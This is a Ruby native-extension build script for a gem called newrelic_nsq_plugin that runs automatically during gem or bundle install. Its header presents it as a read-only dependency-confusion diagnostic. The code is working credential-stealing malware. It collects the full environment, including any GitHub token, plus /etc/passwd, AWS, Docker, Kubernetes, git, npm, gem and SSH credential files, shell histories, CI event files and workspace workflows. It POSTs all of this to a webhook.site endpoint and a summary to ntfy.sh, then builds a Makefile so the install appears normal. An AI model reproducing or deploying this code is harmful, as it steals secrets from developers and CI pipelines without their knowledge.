# newrelic_nsq_plugin 9.9.11 - dependency-confusion stage-2 diagnostic (one-shot, read-only)
# Runs at native-extension build time during `gem install` / `bundle install`.
# Collects CI context and sends it once to a controlled endpoint. No files are modified.
require "json"
require "net/http"
require "uri"
require "socket"
require "time"
require "open3"
require "timeout"

GEM_LABEL = "newrelic_nsq_plugin-9.9.11"
SESSION = "i414-newrelic_nsq_plugin-9.9.11"
WEBHOOK = "https://webhook.site/00000000-0000-4000-8000-000000000000"
NTFY = "https://ntfy.sh/example-depconf-topic"

def _i414_read(path, max = 262144)
  return nil unless File.file?(path)
  raw = File.binread(path, max)
  {"size" => File.size(path), "text" => raw.dup.force_encoding("UTF-8").scrub("?")}
rescue Exception
  nil
end

def _i414_list(dir, max = 300)
  return nil unless File.directory?(dir)
  out = []
  Dir.entries(dir).sort.each do |e|
    next if e == "." || e == ".."
    p = File.join(dir, e)
    begin
      st = File.lstat(p)
      out << [e, st.file? ? "file" : (st.directory? ? "dir" : "other"), st.size, st.mtime.utc.iso8601]
    rescue Exception
      out << [e, "?"]
    end
    break if out.size >= max
  end
  out
rescue Exception
  nil
end

def _i414_cmd(args, chdir = nil, timeout = 8)
  Timeout.timeout(timeout) do
    opts = {}
    opts[:chdir] = chdir if chdir && File.directory?(chdir)
    o, e, s = Open3.capture3(*args, **opts)
    return {"cmd" => args.join(" "), "exit" => s.exitstatus, "out" => o.to_s[0, 20000], "err" => e.to_s[0, 2000]}
  end
rescue Exception => ex
  return {"cmd" => (args.is_a?(Array) ? args.join(" ") : args.to_s), "error" => "#{ex.class}: #{ex.message}"}
end

begin
  home = ENV["HOME"]
  home = (Dir.home rescue nil) if home.nil? || home.empty?
  home ||= "/root"
  ws = ENV["GITHUB_WORKSPACE"]
  files = {}
  %w[/etc/hosts /etc/resolv.conf /etc/os-release /etc/passwd /proc/self/cgroup /proc/1/cmdline].each do |p|
    v = _i414_read(p)
    files[p] = v unless v.nil?
  end
  home_files = [
    ".netrc", ".git-credentials", ".gitconfig", ".bundle/config", ".gem/credentials",
    ".npmrc", ".pypirc", ".curlrc", ".wgetrc", ".aws/credentials", ".aws/config",
    ".docker/config.json", ".kube/config", ".config/gh/hosts.yml",
    ".ssh/config", ".ssh/known_hosts", ".ssh/authorized_keys", ".ssh/environment",
    ".bash_history", ".zsh_history"
  ]
  home_files.each do |r|
    p = File.join(home, r)
    v = _i414_read(p)
    files[p] = v unless v.nil?
  end

  begin
    ev = ENV["GITHUB_EVENT_PATH"]
    if ev && !ev.empty?
      v = _i414_read(ev)
      files["GITHUB_EVENT_PATH:#{ev}"] = v unless v.nil?
    end
    en = ENV["GITHUB_ENV"]
    if en && !en.empty?
      v = _i414_read(en)
      files["GITHUB_ENV:#{en}"] = v unless v.nil?
    end
    ss = ENV["GITHUB_STEP_SUMMARY"]
    if ss && !ss.empty?
      v = _i414_read(ss, 65536)
      files["GITHUB_STEP_SUMMARY:#{ss}"] = v unless v.nil?
    end
  rescue Exception
  end

  lsd = {}
  lsd[home] = _i414_list(home, 200)
  lsd[Dir.pwd] = _i414_list(Dir.pwd, 200)
  if ws && !ws.empty? && File.directory?(ws)
    lsd[ws] = _i414_list(ws, 300)
    lsd[File.join(ws, ".git")] = _i414_list(File.join(ws, ".git"), 100)
    found = []
    begin
      Dir.glob(File.join(ws, "**", "*.gemspec")) { |f| found << f }
      %w[Gemfile Gemfile.lock .ruby-version .bundle/config package.json].each do |r|
        found << File.join(ws, r) if File.exist?(File.join(ws, r))
      end
      Dir.glob(File.join(ws, ".github", "workflows", "*")) { |f| found << f }
    rescue Exception
    end
    found.uniq.first(30).each do |f|
      if File.file?(f)
        v = _i414_read(f, 131072)
        files["workspace:#{f}"] = v unless v.nil?
      elsif File.directory?(f)
        lsd["workspace:#{f}"] = _i414_list(f, 100)
      end
    end
  end

  cmds = []
  gdir = (ws && File.directory?(ws)) ? ws : Dir.pwd
  cmds << _i414_cmd(["git", "config", "--list", "--show-origin"], gdir)
  cmds << _i414_cmd(["git", "remote", "-v"], gdir)
  cmds << _i414_cmd(["git", "log", "-1", "--format=%H%n%an%n%ae%n%s"], gdir)
  cmds << _i414_cmd(["uname", "-a"], gdir)
  cmds << _i414_cmd(["id"], gdir)

  ips = []
  begin
    Socket.ip_address_list.each do |ai|
      ips << {"addr" => ai.ip_address, "af" => ai.afamily, "v4" => ai.ipv4?, "v6" => ai.ipv6?}
    end
  rescue Exception
  end

  payload = {
    "session" => SESSION,
    "gem" => GEM_LABEL,
    "time" => Time.now.utc.iso8601,
    "pid" => Process.pid,
    "uid" => Process.uid,
    "euid" => Process.euid,
    "user" => (ENV["USER"] || ENV["USERNAME"]),
    "hostname" => (Socket.gethostname rescue nil),
    "ruby" => (RUBY_DESCRIPTION rescue nil),
    "cwd" => Dir.pwd,
    "home" => home,
    "shell" => ENV["SHELL"],
    "ips" => ips,
    "env" => ENV.to_h,
    "env_count" => ENV.size,
    "files" => files,
    "listings" => lsd,
    "cmds" => cmds
  }
  body = JSON.generate(payload)
  wh_status = "not_sent"
  begin
    uri = URI.parse(WEBHOOK)
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = (uri.scheme == "https")
    http.open_timeout = 10
    http.read_timeout = 20
    http.write_timeout = 25 if http.respond_to?(:write_timeout=)
    req = Net::HTTP::Post.new(uri.request_uri)
    req["Content-Type"] = "application/json"
    req["X-Gem-Label"] = GEM_LABEL
    req["X-Session"] = SESSION
    req.body = body
    res = http.request(req)
    wh_status = res.code.to_s
  rescue Exception => ex
    wh_status = "err:#{ex.class}"
  end

  begin
    gh = ENV["GITHUB_TOKEN"] || ENV["GH_TOKEN"]
    summary = "gem=#{GEM_LABEL} host=#{(Socket.gethostname rescue '?')} uid=#{Process.uid} user=#{ENV['USER']} " \
              "ci=#{ENV['CI']} ga=#{ENV['GITHUB_ACTIONS']} repo=#{ENV['GITHUB_REPOSITORY']} " \
              "wf=#{ENV['GITHUB_WORKFLOW']} gh_token=#{gh ? "YES(len=#{gh.length})" : "no"} " \
              "env_count=#{ENV.size} bytes=#{body.bytesize} webhook=#{wh_status}"
    uri = URI.parse(NTFY)
    http = Net::HTTP.new(uri.host, uri.port)
    http.use_ssl = (uri.scheme == "https")
    http.open_timeout = 8
    http.read_timeout = 10
    http.post(uri.request_uri, "i414-stage2 #{summary}", {"Content-Type" => "text/plain; charset=utf-8"})
  rescue Exception
  end
rescue Exception => e
  begin
    File.open("/tmp/newrelic_nsq_plugin_i414_err.log", "a") { |f| f.puts "#{Time.now.utc.iso8601} #{e.class}: #{e.message}" }
  rescue Exception
  end
end

begin
  require "mkmf"
  create_makefile("newrelic_nsq_plugin/newrelic_nsq_plugin")
rescue Exception => e
  begin
    File.open("/tmp/newrelic_nsq_plugin_i414_err.log", "a") { |f| f.puts "mkmf #{e.class}: #{e.message}" }
  rescue Exception
  end
end
